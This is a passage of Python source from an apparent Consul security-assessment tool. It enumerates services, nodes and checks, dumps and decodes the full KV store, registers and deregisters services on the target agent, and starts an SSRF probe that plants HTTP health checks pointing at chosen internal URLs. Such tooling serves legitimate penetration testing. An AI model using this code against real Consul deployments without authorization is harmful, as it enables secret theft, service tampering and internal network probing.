    if auth_mode and not context.matches_intended_credentials:
        reason += "; submitted credential is replaced or confounded"

    def unverified_scopes() -> dict[str, Any]:
        return {name: {"ok": None, "count": None, "status": None, "error": reason} for name in _CONSUL_SCOPE_NAMES}

    result: dict[str, Any] = {
        "http_auth_context": {
            "source": "custom_headers",
            "header_names": list(context.custom_header_names),
            "replaced_header_names": list(context.replaced_header_names),
            "reason": reason,
        },
        "auth_inference_error": reason,
        "anonymous_scopes": unverified_scopes(),
        "anonymous_self_ok": None,
        "anonymous_self_error": reason,
        "custom_header_scopes": anonymous_scopes,
        "custom_header_self": {key: value for key, value in anonymous_self.items() if key != "payload"},
        "inventory_source": "custom_headers",
        "auth_required": None,
    }
    if auth_mode:
        result["custom_header_auth_scopes"] = auth_scopes
        if not context.matches_intended_credentials:
            result["auth_scopes"] = unverified_scopes()
        result["credential_state"] = (
            "valid" if auth_valid is True else "invalid" if auth_valid is False else "unverified"
        )
        if auth_valid is None:
            result["credential_verification_reason"] = reason
    return result


def _scope_bools_suffix(scopes: dict[str, Any]) -> str:
    parts: list[str] = []
    for name in _CONSUL_SCOPE_NAMES:
        entry = scopes.get(name) or {}
        parts.append(f"({name}:{_bool_text(entry.get('ok'))})")
    return " ".join(parts)


def _scope_status_detail_lines(prefix: str, scopes: dict[str, Any], *, debug: bool = False) -> list[str]:
    lines: list[str] = []
    for name in _CONSUL_SCOPE_NAMES:
        entry = scopes.get(name) or {}
        if bool(entry.get("ok")):
            continue
        error = str(entry.get("error") or "").strip()
        status = entry.get("status")
        if error:
            safe_error = json.dumps(error, ensure_ascii=False)[1:-1]
            detail = safe_error if debug else _clip(safe_error, 96)
            if isinstance(status, int) and status > 0:
                lines.append(f"{prefix} {name} err={detail} status={status}")
            else:
                lines.append(f"{prefix} {name} err={detail}")
    return lines


def _bool_text(value: bool | None) -> str:
    if value is True:
        return "True"
    if value is False:
        return "False"
    return "unknown"


# ──────────────────────────────── SSRF (оригинал без изменений) ────────────────────────────────


def _normalize_ssrf_path(path_str: str | None) -> tuple[str, str] | None:
    raw = (path_str or "").strip()
    if not raw:
        return None
    parsed_query = ""
    parsed_path = raw
    if "://" in raw:
        try:
            parsed = urllib.parse.urlsplit(raw)
        except ValueError:
            return None
        parsed_path = parsed.path or "/"
        parsed_query = parsed.query
    else:
        if "?" in raw:
            parsed_path, parsed_query = raw.split("?", 1)
        else:
            parsed_path, parsed_query = raw, ""
    parsed_path = parsed_path.strip() or "/"
    if not parsed_path.startswith("/"):
        parsed_path = f"/{parsed_path}"
    return parsed_path, parsed_query


def _normalize_ssrf_urls(targets_str: str | None, ports_str: str | None, path_str: str | None = None) -> list[str]:
    if not targets_str:
        return []
    raw_targets = [t.strip() for t in str(targets_str).split(",") if t.strip()]
    if not raw_targets:
        return []
    parsed_ports: list[int] = []
    if ports_str:
        parsed_ports = collect_scan_ports(ports_str)
        if not parsed_ports:
            return []
    path_override = _normalize_ssrf_path(path_str)
    if path_str and path_override is None:
        return []
    results: list[str] = []
    seen: set[str] = set()
    for target in raw_targets:
        candidate_urls: list[str] = []
        if "://" not in target and "/" in target:
            try:
                expanded_hosts = collect_scan_targets(target, max_network_hosts=DEFAULT_MAX_NETWORK_HOSTS)
            except (OSError, ValueError):
                try:
                    ipaddress.ip_network(target, strict=False)
                except ValueError:
                    pass
                else:
                    continue
                expanded_hosts = []
            if expanded_hosts:
                for host in expanded_hosts:
                    if ":" in host and not host.startswith("["):
                        candidate_urls.append(f"http://[{host}]")
                    else:
                        candidate_urls.append(f"http://{host}")
        if not candidate_urls:
            candidate_urls = [target if "://" in target else f"http://{target}"]
        for candidate in candidate_urls:
            try:
                parsed = urllib.parse.urlsplit(candidate)
            except ValueError:
                continue
            scheme = parsed.scheme.lower() or "http"
            if scheme not in {"http", "https"}:
                scheme = "http"
            host = parsed.hostname or ""
            if not host:
                continue
            path = parsed.path or "/"
            query = parsed.query
            if path_override is not None:
                path, query = path_override
            if parsed_ports:
                ports_for_target = parsed_ports
            elif parsed.port is not None:
                ports_for_target = [parsed.port]
            else:
                ports_for_target = [443 if scheme == "https" else 80]
            for port_int in ports_for_target:
                netloc = f"[{host}]" if ":" in host and not host.startswith("[") else host
                netloc += f":{port_int}"
                normalized = urllib.parse.urlunsplit((scheme, netloc, path, query, ""))
                if normalized in seen:
                    continue
                seen.add(normalized)
                results.append(normalized)
    return results


def _consul_put_json(
    host: str,
    port: int,
    path: str,
    timeout: float,
    payload: dict[str, Any],
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
) -> tuple[int, Any, str | None]:
    body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    merged_headers = {"Content-Type": "application/json"}
    if headers:
        merged_headers.update(headers)
    status, raw, _resp_headers, error, _insecure_eff, _tls_auto = _request_with_tls_fallback(
        host,
        port,
        "PUT",
        path,
        timeout,
        use_https=(scheme == "https"),
        insecure=insecure,
        headers=merged_headers,
        body=body,
    )
    if error:
        return status, None, error
    if not raw:
        return status, None, None
    try:
        return status, _parse_json_bytes(raw), None
    except json.JSONDecodeError:
        return status, _decode_body_text(raw), None


def _consul_put_no_body(
    host: str,
    port: int,
    path: str,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
) -> tuple[int, str | None]:
    status, payload, _resp_headers, error, _insecure_eff, _tls_auto = _request_with_tls_fallback(
        host,
        port,
        "PUT",
        path,
        timeout,
        use_https=(scheme == "https"),
        insecure=insecure,
        headers=headers,
    )
    if error:
        return status, error
    if status in {200, 204}:
        return status, None
    body_text = _decode_body_text(payload).strip()
    return status, body_text or f"unexpected status={status}"


def _consul_get_checks(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
) -> tuple[int, dict[str, Any] | None, str | None]:
    status, payload, error, _eff_insecure, _tls_auto = _consul_get_json_any(
        host,
        port,
        "/v1/agent/checks",
        timeout,
        use_https=(scheme == "https"),
        insecure=insecure,
        headers=headers,
    )
    if error:
        return status, None, error
    if status != 200:
        return status, None, f"status={status}"
    if not isinstance(payload, dict):
        return status, None, "invalid checks response"
    return status, payload, None


def _json_compact(value: Any) -> str:
    return json.dumps(value, ensure_ascii=False, separators=(",", ":"))


def _consul_check_script_display(script_value: str | None, args: list[str] | None) -> str | None:
    script_text = str(script_value or "").strip()
    if script_text:
        return script_text
    if not isinstance(args, list):
        return None
    args_text = [str(item or "").strip() for item in args if str(item or "").strip()]
    if not args_text:
        return None
    try:
        joined = shlex.join(args_text)
    except Exception:
        joined = " ".join(args_text)
    return f"<from args> {joined}"


def _consul_agent_checks_list(checks_payload: dict[str, Any]) -> list[dict[str, Any]]:
    def _text_from_entry(entry: dict[str, Any], *keys: str) -> str | None:
        for key in keys:
            value = entry.get(key)
            if isinstance(value, str) and value.strip():
                return value.strip()
        definition = entry.get("Definition")
        if isinstance(definition, dict):
            for key in keys:
                value = definition.get(key)
                if isinstance(value, str) and value.strip():
                    return value.strip()
        return None

    def _enterprise_text_from_entry(entry: dict[str, Any], key: str) -> str | None:
        value = entry.get(key)
        if isinstance(value, str) and value.strip():
            return value.strip()
        enterprise_meta = entry.get("EnterpriseMeta")
        if isinstance(enterprise_meta, dict):
            raw = enterprise_meta.get(key)
            if isinstance(raw, str) and raw.strip():
                return raw.strip()
        definition = entry.get("Definition")
        if isinstance(definition, dict):
            raw = definition.get(key)
            if isinstance(raw, str) and raw.strip():
                return raw.strip()
            enterprise_meta = definition.get("EnterpriseMeta")
            if isinstance(enterprise_meta, dict):
                nested_raw = enterprise_meta.get(key)
                if isinstance(nested_raw, str) and nested_raw.strip():
                    return nested_raw.strip()
        return None

    def _args_from_entry(entry: dict[str, Any]) -> list[str]:
        raw = entry.get("Args")
        if not isinstance(raw, list):
            definition = entry.get("Definition")
            raw = definition.get("Args") if isinstance(definition, dict) else None
        if not isinstance(raw, list):
            return []
        out: list[str] = []
        for item in raw:
            text = str(item or "").strip()
            if text:
                out.append(text)
        return out

    items: list[dict[str, Any]] = []
    for check_id, raw_entry in sorted(checks_payload.items(), key=lambda item: str(item[0])):
        if not isinstance(raw_entry, dict):
            continue
        raw_definition = raw_entry.get("Definition")
        definition_json: str | None = None
        if isinstance(raw_definition, (dict, list)):
            try:
                definition_json = _json_compact(raw_definition)
            except (TypeError, ValueError):
                definition_json = str(raw_definition)
        args = _args_from_entry(raw_entry)
        script_text = _consul_check_script_display(_text_from_entry(raw_entry, "Script"), args)
        item = {
            "check_id": str(check_id).strip() or "-",
            "name": str(raw_entry.get("Name") or "").strip() or "-",
            "status": str(raw_entry.get("Status") or "").strip() or "-",
            "service_id": str(raw_entry.get("ServiceID") or "").strip() or None,
            "notes": str(raw_entry.get("Notes") or "").strip() or None,
            "output": str(raw_entry.get("Output") or "").strip() or None,
            "args": args,
            "script": script_text,
            "type": _text_from_entry(raw_entry, "Type"),
            "http": _text_from_entry(raw_entry, "HTTP", "Http"),
            "tcp": _text_from_entry(raw_entry, "TCP", "Tcp"),
            "grpc": _text_from_entry(raw_entry, "GRPC", "Grpc"),
            "method": _text_from_entry(raw_entry, "Method"),
            "interval": _text_from_entry(raw_entry, "Interval"),
            "timeout": _text_from_entry(raw_entry, "Timeout"),
            "ttl": _text_from_entry(raw_entry, "TTL", "Ttl"),
            "deregister_after": _text_from_entry(raw_entry, "DeregisterCriticalServiceAfter"),
            "namespace": _enterprise_text_from_entry(raw_entry, "Namespace"),
            "partition": _enterprise_text_from_entry(raw_entry, "Partition"),
        }
        if definition_json:
            item["definition_raw"] = definition_json
        items.append(item)
    return items


def _consul_catalog_services_list(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
) -> tuple[list[dict[str, Any]] | None, str | None]:
    status, payload, error, _eff_insecure, _tls_auto = _consul_get_json_any(
        host,
        port,
        "/v1/catalog/services",
        timeout,
        use_https=(scheme == "https"),
        insecure=insecure,
        headers=headers,
    )
    if error:
        return None, error
    if status != 200:
        if _unauthorized_status(status):
            return None, "Unauthorized" if status == 401 else "Forbidden"
        return None, f"status={status}"
    if not isinstance(payload, dict):
        return None, "invalid services response"

    items: list[dict[str, Any]] = []
    for name in sorted(payload.keys(), key=lambda v: str(v).lower()):
        tags_raw = payload.get(name)
        tags: list[str] = []
        if isinstance(tags_raw, list):
            for tag in tags_raw:
                tag_text = str(tag or "").strip()
                if tag_text:
                    tags.append(tag_text)
        service_name = str(name or "").strip()
        if not service_name:
            continue
        items.append(
            {
                "name": service_name,
                "tags": tags,
            }
        )
    return items, None


def _normalize_inline_text(value: str) -> str:
    return " ".join(str(value or "").split())


def _decode_consul_kv_value(raw_value: Any) -> str:
    if raw_value is None:
        return ""
    if not isinstance(raw_value, str):
        return _normalize_inline_text(str(raw_value))
    if not raw_value:
        return ""
    try:
        decoded = base64.b64decode(raw_value.encode("ascii"), validate=False)
    except (ValueError, TypeError):
        return _normalize_inline_text(raw_value)
    return _normalize_inline_text(decoded.decode("utf-8", errors="replace"))


def _consul_kv_keys_list(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
) -> tuple[list[str] | None, str | None]:
    status, payload, error, _eff_insecure, _tls_auto = _consul_get_json_any(
        host,
        port,
        "/v1/kv/?keys&recurse",
        timeout,
        use_https=(scheme == "https"),
        insecure=insecure,
        headers=headers,
    )
    if error:
        return None, error
    if status == 404:
        return [], None
    if status != 200:
        if _unauthorized_status(status):
            return None, "Unauthorized" if status == 401 else "Forbidden"
        detail = _consul_error_detail_text(payload)
        return None, f"status={status}" + (f" {detail}" if detail else "")
    if not isinstance(payload, list):
        return None, "invalid kv keys response"
    items = [str(item).strip() for item in payload if str(item).strip()]
    return sorted(items, key=str.lower), None


def _stream_consul_kv_keys(
    state: ConsulLifecycleState,
    frontier: DiscoveryFrontier,
    collector: DiscoveryCollector,
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    headers: dict[str, str] | None,
) -> str | None:
    collector.declare_sources("kv_catalog", "kv_values")
    with collector.source_attempt("consul.kv_catalog", scope="complete_key_catalog_response") as evidence:
        error = _read_consul_kv_keys(
            state, frontier, collector, host, port, timeout, scheme=scheme, headers=headers, evidence=evidence
        )
        if error is None:
            evidence.accept()
        return error


def _read_consul_kv_keys(
    state: ConsulLifecycleState,
    frontier: DiscoveryFrontier,
    collector: DiscoveryCollector,
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    headers: dict[str, str] | None,
    evidence: SourceRead,
) -> str | None:
    """Read the unpaginated Consul key array without buffering the response."""
    if state.http is None:
        return "HTTP session unavailable"
    parts: list[str] = []
    invalid = False
    key_length = 0
    skip_key = False

    def on_string(path: JSONPath, fragment: str, final: bool) -> None:
        nonlocal invalid, key_length, skip_key
        if len(path) != 1 or not isinstance(path[0], int):
            invalid = True
            return
        if skip_key:
            if final:
                skip_key = False
                key_length = 0
            return
        key_length += len(fragment)
        if key_length > 4096:
            invalid = True
            skip_key = not final
            key_length = 0
            parts.clear()
            return
        parts.append(fragment)
        if final:
            key = "".join(parts).strip()
            parts.clear()
            key_length = 0
            if key:
                frontier.enqueue(key)

    def on_primitive(_item: tuple[JSONPath, Any]) -> None:
        nonlocal invalid
        invalid = True

    def on_container(path: JSONPath, kind: str) -> None:
        nonlocal invalid
        if path or kind != "array":
            invalid = True

    parser = JSONScalarStream(on_string, on_primitive=on_primitive, on_container=on_container)
    scheme = state.origin_scheme or scheme
    path = state.base_path + "/v1/kv/?keys&recurse"
    url = urllib.parse.urlunsplit((scheme, format_http_authority(state.host or host, state.port or port), path, "", ""))

    def receive(chunk: bytes) -> None:
        if not collector.charge(len(chunk)):
            raise TimeoutError("discover_time")
        if evidence.status == 200:
            parser.feed(chunk)

    def on_response(status: int, _headers: Any) -> None:
        evidence.status = status

    response = state.http.request_stream(
        "GET",
        url,
        on_chunk=receive,
        on_response=on_response,
        headers={"User-Agent": "RedPosture/1.0", "Accept": "application/json", **(headers or {})},
        chunk_size=64 * 1024,
        timeout=max(0.001, min(timeout, collector.deadline - time.monotonic())),
        deadline=collector.deadline,
        allow_cross_origin_redirects=False,
        preserve_authorization_on_cross_origin=False,
    )
    evidence.status = response.status
    if response.status == 404:
        collector.mark_accessible_source()
        return None
    if response.status in {401, 403}:
        return "Unauthorized" if response.status == 401 else "Forbidden"
    if response.status != 200:
        return str(response.error or f"status={response.status}")
    collector.mark_accessible_source()
    if response.error or response.truncated:
        return str(response.error or "response_truncated")
    try:
        parser.finish()
    except (UnicodeError, ValueError):
        invalid = True
    if parser.root_kind != "array" or invalid or parts:
        return "invalid kv keys response"
    return None


def _consul_kv_dump(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
    key_name: str | None = None,
) -> tuple[list[dict[str, Any]] | None, str | None]:
    replay = getattr(_THREAD_LOCAL_LIFECYCLE, "state", None)
    collector = replay.discovery_collector if isinstance(replay, ConsulLifecycleState) else None
    if collector is None or key_name is None:
        return _read_consul_kv_dump(
            host, port, timeout, scheme=scheme, insecure=insecure, headers=headers, key_name=key_name
        )
    collector.declare_sources("kv_catalog", "kv_values")
    with collector.source_attempt("consul.kv_values", scope="complete_selected_KV_value_responses") as evidence:
        result = _read_consul_kv_dump(
            host, port, timeout, scheme=scheme, insecure=insecure, headers=headers, key_name=key_name
        )
        if result[1] is None:
            evidence.accept()
        else:
            evidence.status = 403 if result[1] in {"Unauthorized", "Forbidden"} else None
        return result


def _read_consul_kv_dump(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
    key_name: str | None = None,
) -> tuple[list[dict[str, Any]] | None, str | None]:
    replay = getattr(_THREAD_LOCAL_LIFECYCLE, "state", None)
    collector = replay.discovery_collector if isinstance(replay, ConsulLifecycleState) else None
    if key_name is None and collector is not None and isinstance(replay, ConsulLifecycleState):
        with DiscoveryFrontier() as frontier:
            if replay.http is not None:
                list_error = _stream_consul_kv_keys(
                    replay, frontier, collector, host, port, timeout, scheme=scheme, headers=headers
                )
            else:
                with collector.source_attempt("consul.kv_catalog", scope="complete_key_catalog_response") as evidence:
                    keys, list_error = _consul_kv_keys_list(
                        host, port, timeout, scheme=scheme, insecure=insecure, headers=headers
                    )
                    for key in keys or ():
                        frontier.enqueue(key)
                    if keys is not None:
                        collector.mark_accessible_source()
                    if keys is not None and list_error is None:
                        evidence.accept()
                    elif list_error in {"Unauthorized", "Forbidden"}:
                        evidence.status = 403
            if list_error:
                reason = "access_denied" if list_error in {"Unauthorized", "Forbidden"} else str(list_error)
                collector.partial("kv", reason)
                if list_error in {"Unauthorized", "Forbidden"}:
                    return None, list_error
            items: list[dict[str, Any]] = []
            errors: list[str] = [str(list_error)] if list_error else []
            retain_items = not bool(getattr(collector.ctx.args, "_discover_implicit_dump", False))
            discovered_key = frontier.pop()
            if discovered_key is None and list_error:
                return None, list_error
            while True:
                if discovered_key is None:
                    break
                if not collector.allowed():
                    errors.append("time_budget")
                    break
                one, one_error = _consul_kv_dump(
                    host, port, timeout, scheme=scheme, insecure=insecure, headers=headers, key_name=discovered_key
                )
                if retain_items:
                    items.extend(one or ())
                if one_error:
                    reason = "access_denied" if one_error in {"Unauthorized", "Forbidden"} else one_error
                    collector.partial(f"kv/{discovered_key}", reason)
                    errors.append(f"{discovered_key}: {one_error}")
                    if one_error in {"time_budget", "byte_budget"}:
                        break
                discovered_key = frontier.pop()
            return items, "; ".join(errors) or None
    if key_name:
        key_path = f"/v1/kv/{urllib.parse.quote(key_name, safe='/')}"
    else:
        key_path = "/v1/kv/?recurse"
    status, payload, error, _eff_insecure, _tls_auto = _consul_get_json_any(
        host,
        port,
        key_path,
        timeout,
        use_https=(scheme == "https"),
        insecure=insecure,
        headers=headers,
    )
    if error:
        if collector is not None:
            collector.partial("kv", error)
        return None, error
    if status == 404 and key_name:
        if collector is not None:
            collector.mark_accessible_source()
        return [], None
    if status != 200:
        if _unauthorized_status(status):
            if collector is not None:
                collector.partial("kv", "access_denied")
            return None, "Unauthorized" if status == 401 else "Forbidden"
        if collector is not None:
            collector.partial("kv", f"status={status}")
        return None, f"status={status}"
    if not isinstance(payload, list):
        if collector is not None:
            collector.partial("kv", "invalid kv dump response")
        return None, "invalid kv dump response"

    decoded_items: list[dict[str, Any]] = []
    invalid_entries = False
    if collector is not None and key_name:
        collector.mark_accessible_source()
    for entry in payload:
        if not isinstance(entry, dict):
            invalid_entries = True
            continue
        key = str(entry.get("Key") or "").strip()
        if not key:
            invalid_entries = True
            continue
        item = {
            "key": key,
            "value": _decode_consul_kv_value(entry.get("Value")),
            "flags": entry.get("Flags"),
            "modify_index": entry.get("ModifyIndex"),
        }
        if collector is not None and key_name:
            collector.scan_base64_payload(
                f"kv_dump_items.{key}", entry.get("Value") or "", field_name=key.rsplit("/", 1)[-1]
            )
            if not collector.allowed():
                return decoded_items, "time_budget"
        decoded_items.append(item)
    decoded_items.sort(key=lambda item: str(item.get("key") or "").lower())
    if invalid_entries and collector is not None:
        collector.partial("kv", "invalid kv dump entry")
        return decoded_items, "invalid kv dump entry"
    return decoded_items, None


def _consul_agent_members_list(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
) -> tuple[list[dict[str, Any]] | None, str | None]:
    status, payload, error, _eff_insecure, _tls_auto = _consul_get_json_any(
        host,
        port,
        "/v1/agent/members",
        timeout,
        use_https=(scheme == "https"),
        insecure=insecure,
        headers=headers,
    )
    if error:
        return None, error
    if status != 200:
        if _unauthorized_status(status):
            return None, "Unauthorized" if status == 401 else "Forbidden"
        return None, f"status={status}"
    if not isinstance(payload, list):
        return None, "invalid agent members response"

    items: list[dict[str, Any]] = []
    for entry in payload:
        if not isinstance(entry, dict):
            continue
        tags = as_dict(entry.get("Tags"))
        name = str(entry.get("Name") or "").strip()
        if not name:
            continue
        items.append(
            {
                "name": name,
                "addr": str(entry.get("Addr") or "").strip() or None,
                "port": entry.get("Port"),
                "status": entry.get("Status"),
                "role": str(tags.get("role") or "").strip() or None,
                "dc": str(tags.get("dc") or "").strip() or None,
            }
        )
    items.sort(key=lambda item: str(item.get("name") or "").lower())
    return items, None


def _consul_catalog_nodes_list(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
) -> tuple[list[dict[str, Any]] | None, str | None]:
    status, payload, error, _eff_insecure, _tls_auto = _consul_get_json_any(
        host,
        port,
        "/v1/catalog/nodes",
        timeout,
        use_https=(scheme == "https"),
        insecure=insecure,
        headers=headers,
    )
    if error:
        return None, error
    if status != 200:
        if _unauthorized_status(status):
            return None, "Unauthorized" if status == 401 else "Forbidden"
        return None, f"status={status}"
    if not isinstance(payload, list):
        return None, "invalid catalog nodes response"

    items: list[dict[str, Any]] = []
    for entry in payload:
        if not isinstance(entry, dict):
            continue
        name = str(entry.get("Node") or "").strip()
        if not name:
            continue
        items.append(
            {
                "name": name,
                "address": str(entry.get("Address") or "").strip() or None,
                "datacenter": str(entry.get("Datacenter") or "").strip() or None,
            }
        )
    items.sort(key=lambda item: str(item.get("name") or "").lower())
    return items, None


def _consul_health_service_instances(
    host: str,
    port: int,
    service_name: str,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None = None,
    agent_checks: dict[str, Any] | None = None,
) -> tuple[list[dict[str, Any]] | None, str | None]:
    path = f"/v1/health/service/{urllib.parse.quote(service_name, safe='')}"
    status, payload, error, _eff_insecure, _tls_auto = _consul_get_json_any(
        host,
        port,
        path,
        timeout,
        use_https=(scheme == "https"),
        insecure=insecure,
        headers=headers,
    )
    if error:
        return None, error
    if status != 200:
        if _unauthorized_status(status):
            return None, "Unauthorized" if status == 401 else "Forbidden"
        return None, f"status={status}"
    if not isinstance(payload, list):
        return None, "invalid health service response"

    def _check_text(*objs: Any, keys: tuple[str, ...]) -> str | None:
        for obj in objs:
            if not isinstance(obj, dict):
                continue
            for key in keys:
                value = obj.get(key)
                if isinstance(value, str) and value.strip():
                    return value.strip()
            definition = obj.get("Definition")
            if isinstance(definition, dict):
                for key in keys:
                    value = definition.get(key)
                    if isinstance(value, str) and value.strip():
                        return value.strip()
        return None

    def _check_enterprise_text(*objs: Any, key: str) -> str | None:
        for obj in objs:
            if not isinstance(obj, dict):
                continue
            value = obj.get(key)
            if isinstance(value, str) and value.strip():
                return value.strip()
            enterprise_meta = obj.get("EnterpriseMeta")
            if isinstance(enterprise_meta, dict):
                raw = enterprise_meta.get(key)
                if isinstance(raw, str) and raw.strip():
                    return raw.strip()
            definition = obj.get("Definition")
            if isinstance(definition, dict):
                raw = definition.get(key)
                if isinstance(raw, str) and raw.strip():
                    return raw.strip()
                enterprise_meta = definition.get("EnterpriseMeta")
                if isinstance(enterprise_meta, dict):
                    nested_raw = enterprise_meta.get(key)
                    if isinstance(nested_raw, str) and nested_raw.strip():
                        return nested_raw.strip()
        return None

    def _check_args(*objs: Any) -> list[str]:
        for obj in objs:
            if not isinstance(obj, dict):
                continue
            raw = obj.get("Args")
            if not isinstance(raw, list):
                definition = obj.get("Definition")
                raw = definition.get("Args") if isinstance(definition, dict) else None
            if not isinstance(raw, list):
                continue
            out: list[str] = []
            for item in raw:
                item_text = str(item or "").strip()
                if item_text:
                    out.append(item_text)
            if out:
                return out
        return []

    def _check_definition_json(*objs: Any) -> str | None:
        for obj in objs:
            if not isinstance(obj, dict):
                continue
            definition = obj.get("Definition")
            if isinstance(definition, (dict, list)):
                try:
                    return _json_compact(definition)
                except (TypeError, ValueError):
                    return str(definition)
        return None

    instances: list[dict[str, Any]] = []
    for entry in payload:
        if not isinstance(entry, dict):
            continue
        node_obj = as_dict(entry.get("Node"))
        service_obj = as_dict(entry.get("Service"))
        checks_obj = as_list(entry.get("Checks"))

        node_name = str(node_obj.get("Node") or "").strip() or "-"
        node_addr = str(node_obj.get("Address") or "").strip() or "-"
        node_dc = str(node_obj.get("Datacenter") or "").strip() or "-"
        svc_id = str(service_obj.get("ID") or "").strip() or "-"
        svc_addr = str(service_obj.get("Address") or service_obj.get("ServiceAddress") or "").strip() or "-"
        svc_port_raw = service_obj.get("Port")
        try:
            svc_port = int(svc_port_raw) if svc_port_raw is not None else None
        except (TypeError, ValueError):
            svc_port = None
        svc_meta = as_dict(service_obj.get("Meta"))

        parsed_checks: list[dict[str, Any]] = []
        for check in checks_obj:
            if not isinstance(check, dict):
                continue
            check_id = str(check.get("CheckID") or "").strip() or "-"
            agent_check = agent_checks.get(check_id) if isinstance(agent_checks, dict) else None
            if not isinstance(agent_check, dict):
                agent_check = None
            raw_service_id = str(check.get("ServiceID") or "").strip() or None
            if svc_id != "-":
                is_related = bool(
                    (raw_service_id and raw_service_id == svc_id)
                    or check_id == f"service:{svc_id}"
                    or check_id == svc_id
                )
                if not is_related:
                    continue
            check_name = str(check.get("Name") or "").strip() or "-"
            status_text = str(check.get("Status") or "").strip() or "-"
            notes = str(check.get("Notes") or "").strip() or None
            output = str(check.get("Output") or "").strip() or None
            if notes is None and agent_check is not None:
                notes = str(agent_check.get("Notes") or "").strip() or None
            args = _check_args(check, agent_check)
            script_text = _consul_check_script_display(_check_text(check, agent_check, keys=("Script",)), args)
            parsed_checks.append(
                {
                    "check_id": check_id,
                    "name": check_name,
                    "status": status_text,
                    "service_id": raw_service_id,
                    "notes": notes,
                    "output": output,
                    "args": args,
                    "script": script_text,
                    "type": _check_text(check, agent_check, keys=("Type",)),
                    "http": _check_text(check, agent_check, keys=("HTTP", "Http")),
                    "tcp": _check_text(check, agent_check, keys=("TCP", "Tcp")),
                    "grpc": _check_text(check, agent_check, keys=("GRPC", "Grpc")),
                    "method": _check_text(check, agent_check, keys=("Method",)),
                    "interval": _check_text(check, agent_check, keys=("Interval",)),
                    "timeout": _check_text(check, agent_check, keys=("Timeout",)),
                    "ttl": _check_text(check, agent_check, keys=("TTL", "Ttl")),
                    "deregister_after": _check_text(
                        check,
                        agent_check,
                        keys=("DeregisterCriticalServiceAfter",),
                    ),
                    "namespace": _check_enterprise_text(check, agent_check, key="Namespace"),
                    "partition": _check_enterprise_text(check, agent_check, key="Partition"),
                    "definition_raw": _check_definition_json(check, agent_check),
                }
            )

        parsed_checks.sort(
            key=lambda item: (
                str(item.get("service_id") or ""),
                str(item.get("check_id") or ""),
                str(item.get("name") or ""),
            )
        )
        instances.append(
            {
                "service_name": service_name,
                "node_name": node_name,
                "node_address": node_addr,
                "node_datacenter": node_dc,
                "service_id": svc_id,
                "service_address": svc_addr,
                "service_port": svc_port,
                "meta": {str(k): str(v) for k, v in svc_meta.items()},
                "checks": parsed_checks,
            }
        )

    instances.sort(
        key=lambda item: (
            str(item.get("node_name") or ""),
            str(item.get("service_address") or ""),
            int(item.get("service_port") or 0),
            str(item.get("service_id") or ""),
        )
    )
    return instances, None


def _consul_service_action(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None,
    service_name: str,
    delete: bool,
    service_args: str | None = None,
) -> dict[str, Any]:
    service_id = service_name.strip()
    action = "delete" if delete else "create"
    result: dict[str, Any] = {
        "name": service_id,
        "id": service_id,
        "action": action,
        "ok": False,
        "status": None,
        "error": None,
        "args": service_args or None,
    }
    if not service_id:
        result["error"] = "empty service name"
        return result

    if delete:
        delete_ids = [service_id]
        # Consul deregistration expects a service ID. Users often provide a service name,
        # so resolve it via /v1/agent/services as a fallback.
        status_lookup, services_payload, lookup_error, _eff_insecure, _tls_auto = _consul_get_json_any(
            host,
            port,
            "/v1/agent/services",
            timeout,
            use_https=(scheme == "https"),
            insecure=insecure,
            headers=headers,
        )
        if lookup_error is None and status_lookup == 200 and isinstance(services_payload, dict):
            for candidate_id, candidate in services_payload.items():
                if not isinstance(candidate, dict):
                    continue
                candidate_name = str(candidate.get("Service") or candidate.get("Name") or "").strip()
                candidate_service_id = str(candidate.get("ID") or candidate_id or "").strip()
                if (
                    candidate_service_id
                    and candidate_service_id not in delete_ids
                    and (candidate_name == service_id or candidate_service_id == service_id)
                ):
                    delete_ids.append(candidate_service_id)

        status = 0
        error: str | None = None
        for delete_id in delete_ids:
            status, error = _consul_put_no_body(
                host,
                port,
                f"/v1/agent/service/deregister/{urllib.parse.quote(delete_id, safe='')}",
                timeout,
                scheme=scheme,
                insecure=insecure,
                headers=headers,
            )
            if error is None and status in {200, 204}:
                result["ok"] = True
                result["id"] = delete_id
                break
        result["status"] = status
        if not result["ok"]:
            result["error"] = error or f"status={status}"
        return result

    payload = {
        "ID": service_id,
        "Name": service_id,
        "Tags": ["redposture"],
        "Port": 65535,
    }
    if service_args:
        payload["Meta"] = {"redposture_args": service_args}
    status, _resp_payload, error = _consul_put_json(
        host,
        port,
        "/v1/agent/service/register",
        timeout,
        payload,
        scheme=scheme,
        insecure=insecure,
        headers=headers,
    )
    result["status"] = status
    if error is None and status in {200, 204}:
        result["ok"] = True
    else:
        result["error"] = error or f"status={status}"
    return result


def _consul_ssrf_probe(
    host: str,
    port: int,
    timeout: float,
    *,
    scheme: str,
    insecure: bool,
    headers: dict[str, str] | None,
    target_url: str,
) -> dict[str, Any]:
    seed = f"{time.time_ns()}:{target_url}".encode("utf-8", errors="ignore")
    check_id = "redposture-ssrf-" + base64.urlsafe_b64encode(seed)[:10].decode("ascii", errors="ignore").rstrip("=")
    # Keep the check interval short so the first run happens quickly; user timeout controls
    # the HTTP probe timeout, not the scheduler cadence.
    interval_seconds = 1
    timeout_seconds = max(1, int(round(max(timeout, 0.2))))
    payload = {
        "ID": check_id,
        "Name": "RedPosture SSRF Check",
